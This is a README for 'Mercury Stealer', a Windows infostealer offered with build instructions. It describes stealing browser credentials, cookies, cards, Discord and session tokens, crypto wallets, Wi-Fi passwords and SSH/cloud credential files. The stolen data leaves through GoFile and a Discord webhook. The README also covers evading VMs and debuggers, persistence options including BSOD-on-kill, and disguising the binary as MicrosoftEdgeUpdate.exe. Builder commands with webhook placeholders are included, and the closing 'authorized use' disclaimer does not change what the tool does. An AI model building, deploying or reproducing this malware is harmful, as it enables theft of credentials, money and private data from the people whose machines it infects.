# Mercury Stealer

**Mercury Stealer** is a Windows infostealer written in C++17 with no external runtime
dependencies. It collects browser data, Discord tokens, session data, crypto wallets,
documents and system information, packs everything into a ZIP, and exfiltrates it through
GoFile and a Discord webhook.

<p align="center">
  <img src="assets/banner.gif" alt="Mercury Stealer — animated banner" width="100%">
</p>

![platform](https://img.shields.io/badge/platform-Windows%2010%2F11-blue)
![language](https://img.shields.io/badge/language-C%2B%2B17-orange)
![version](https://img.shields.io/badge/version-3.0-black)
![license](https://img.shields.io/badge/license-MIT-green)

## Quick start

1. **Requirements:** Windows 10/11 x64 and [MSYS2](https://www.msys2.org/) with the UCRT64
   toolchain (`g++`, `windres`, `make`).
2. **Webhook:** no webhook is bundled. Set your own with
   `build_tool.exe --webhook "https://discord.com/api/webhooks/<ID>/<TOKEN>"`, or edit
   `src/config.hpp` before using the Makefile.
3. **Build:** run `make`, or run `build_tool.exe`. Output is
   `bin/MicrosoftEdgeUpdate.exe`.
4. **Run:** execute on your own machine or inside an authorized test VM.

> The anti-analysis gate is active by default. A virtual machine or debugger will make
> the binary exit silently after a short jitter delay — that is expected behavior.

## Features

**Browser data**
- Chrome, Brave, Edge, Chrome Beta, Opera, Vivaldi and Yandex via the embedded Chromelevator
- Firefox raw profile capture (`logins.json`, `key4.db`, `cookies.sqlite`, `places.sqlite`, …)
- Passwords, cookies, cards, addresses and history (real JSON parser; nested objects, arrays, JSON-lines and Unicode escapes)
- App-Bound Encryption bypass via the embedded Chromelevator

**Tokens and accounts**
- Discord tokens from LevelDB (ASCII/UTF-8 and UTF-16LE)
- Roblox `.ROBLOSECURITY` validation
- Instagram, TikTok, X/Twitter, Reddit, Spotify, Twitch and Riot Games session validation

**Wallets and games**
- MetaMask, Binance, Phantom, Coinbase, Tonkeeper, Ronin, TrustWallet, BitKeep, OKX, Coin98, Solflare, XDefi, Slope
- `Local Extension Settings`, `Sync Extension Settings`, `IndexedDB` and `Local Storage`
- Exodus, Electrum, Steam, Epic Games, Ubisoft, Telegram Desktop (`tdata`), Growtopia

**System and network**
- Hostname, user, CPU, RAM, OS build, uptime, architecture, public IP/geo/ISP
- Installed antivirus (directory + service checks, including Windows Defender)
- Wi-Fi passwords (exported via `netsh wlan export profile key=clear`)
- `systeminfo`, `netstat -ano`, `arp -a`
- Clipboard text/files, DPI-aware virtual-desktop screenshot (JPEG), best-effort webcam capture
- Files of interest from Desktop, Documents, Downloads, `.ssh`, `.aws`, `.config`, `.kube`, `.docker`, `.gnupg`, `.azure`, OneDrive, AppData and project folders

**Anti-analysis**
- Weighted VM/sandbox detection: CPUID hypervisor, SMBIOS/firmware, BIOS/disk registry, VM MAC prefixes, sandbox DLLs, VM services and driver files, weak hardware, recent boot, small screen, sandbox usernames, idle sessions
- Debugger checks: PEB, `NtQueryInformationProcess`, kernel debugger, hardware breakpoints, `NtSetInformationThread`
- Analysis-tool process scan (x64dbg, IDA, Ghidra, Frida, ProcMon, Wireshark, …)
- Single-instance mutex and random start jitter

**Packaging and exfiltration**
- Own ZIP writer with store + deflate (no libzip), CRC32, UTF-8 names
- GoFile upload with provider/response retries
- Discord embed with counters + download link; ZIP attachment fallback (≤ 8 MB)
- Native recursive copy, direct exe spawns (no PowerShell / `cmd /c` pipeline), no Desktop log
- Cleanup of ZIP, staging and temp artifacts on normal exit

## Persistence (optional, compile-time)

Persistence is **off by default**. Enable any combination with `--persist` on the builder
or `-D` flags in the Makefile:

| Flag | Technique | Admin |
|------|-----------|:-----:|
| `PERSIST_STARTUP` | Startup folder copy | — |
| `PERSIST_REGUSER` | `HKCU\...\Run` | — |
| `PERSIST_REGHKLM` | `HKLM\...\Run` | ✔ |
| `PERSIST_SYS32` | Copy to `System32` under a random name | ✔ |
| `PERSIST_SCHTASKS` | Hourly scheduled task | ✔ |
| `PERSIST_CRITICAL` | `RtlSetProcessIsCritical` (BSOD on kill) | ✔ |
| `PERSIST_BLOCK_TASKMGR` | Blocks Task Manager (restored at exit) | ✔ |

## How it works

```
WinMain
  ├─ DPI awareness, single-instance mutex, random jitter
  ├─ anti-analysis gate (abort silently if hostile)
  ├─ kill browsers / messengers
  ├─ optional persistence
  ├─ collect browser, system, Discord, wallet, file, Wi-Fi, screenshot data
  ├─ run Chromelevator → parse browser passwords/cookies/cards/addresses/history
  ├─ validate sessions with stolen cookies
  ├─ build ZIP (store/deflate)
  ├─ upload to GoFile
  ├─ send Discord embed (or attach ZIP when GoFile failed and ≤ 8 MB)
  └─ delete ZIP + staging, release mutex
```

## Build

### Makefile

```bash
# inside MSYS2 UCRT64
make
# output: bin/MicrosoftEdgeUpdate.exe
make clean
```

### Builder

```bash
build_tool.exe --webhook "https://discord.com/api/webhooks/<ID>/<TOKEN>" --persist "1,2,5"
build_tool.exe --webhook "https://discord.com/api/webhooks/<ID>/<TOKEN>" --persist all
build_tool.exe --webhook "https://discord.com/api/webhooks/<ID>/<TOKEN>" --persist none
```

Without `--webhook`, the builder prompts for a URL. It has **no default** and aborts if
none is supplied. Interactive mode is simply `build_tool.exe`.

The Makefile does not set a webhook: edit `src/config.hpp` (or run
`build_tool.exe --webhook ...` once) before building. **Never commit a real
`src/config.hpp`** — the shipped file contains an empty placeholder.

## Configuration

`src/config.hpp`:

```cpp
#pragma once
inline const wchar_t* WEBHOOK_URL = L"";
```

Set `WEBHOOK_URL` to your own `https://discord.com/api/webhooks/<ID>/<TOKEN>`. With an
empty value the binary still collects and uploads to GoFile, but sends no Discord message.

Full configuration reference: [`docs/CONFIGURATION.md`](docs/CONFIGURATION.md).

## Repository structure

```
.
├── src/
│   ├── main.cpp          # entry point, gate, persistence, orchestration, cleanup
│   ├── stealer.cpp       # collection, parsers, screenshot, webcam
│   ├── exfil.cpp         # ZIP, GoFile, Discord embed + attachment fallback
│   ├── antidebug.cpp     # VM/sandbox/debugger detection
│   ├── common.hpp        # utilities, I/O, random names, process helpers
│   ├── json.hpp          # dependency-free JSON parser
│   ├── deflate.hpp       # fixed-Huffman DEFLATE encoder
│   ├── http.hpp          # shared WinHTTP client
│   ├── config.hpp        # empty webhook placeholder (edit or let builder rewrite)
│   └── resource.rc       # icon, VERSIONINFO, obfuscated Chromelevator blob
├── build_tool.cpp        # interactive/CLI builder
├── Makefile              # MSYS2 build
├── chromelevator_x64.exe # reference copy of the bundled extractor
├── chromelevator_x64.dat # XOR-obfuscated copy embedded in the binary
├── edge.ico
├── bin/MicrosoftEdgeUpdate.exe
├── TEMPLATE/             # Exela layout reference + ASCII art
├── docs/                 # architecture, modules, build, config, exfiltration, security
├── LICENSE
└── README.md
```

## Documentation

| Document | Contents |
|----------|----------|
| [`docs/ARCHITECTURE.md`](docs/ARCHITECTURE.md) | Pipeline, modules, persistence, design decisions |
| [`docs/MODULES.md`](docs/MODULES.md) | Every collector, parser and helper |
| [`docs/BUILD.md`](docs/BUILD.md) | Toolchain, Makefile, builder, flags, troubleshooting |
| [`docs/CONFIGURATION.md`](docs/CONFIGURATION.md) | Webhook, identity, persistence, lists, network |
| [`docs/EXFILTRATION.md`](docs/EXFILTRATION.md) | ZIP format, GoFile, Discord embed, counters |
| [`docs/SECURITY.md`](docs/SECURITY.md) | Secrets, detection surface, limitations, checklist |

## Limitations

- GoFile upload uses the legacy v1 flow; it may require a token or hit rate limits. The
  Discord attachment fallback only covers ZIPs up to 8 MB.
- Firefox passwords are captured raw; NSS decryption is left to offline tooling.
- Session validators depend on third-party endpoints that change over time.
- Webcam capture is best-effort (Video for Windows) and silently skipped without a camera.
- Brand, host and API strings remain plaintext in the binary; Chromelevator is the only
  obfuscated payload.
- Staging cleanup runs on normal exit; a hard crash may leave `%TEMP%\sd_*`.
- `PERSIST_CRITICAL` can BSOD the host if the process is killed — use deliberately.

## Credits and license

- Original codebase: **Und3r / @mercury**
- v3.0 hardening, rebrand and documentation: **@mercury**
- Embed layout reference: **Exela Stealer** (`TEMPLATE/Exela.py`)
- Chromelevator: third-party project embedded as an obfuscated resource

MIT License. See [`LICENSE`](LICENSE).

## Authorized use

Mercury Stealer is provided for authorized security testing, research and educational
use. Do not run it against systems you do not own or have explicit permission to test.
The authors take no responsibility for misuse.
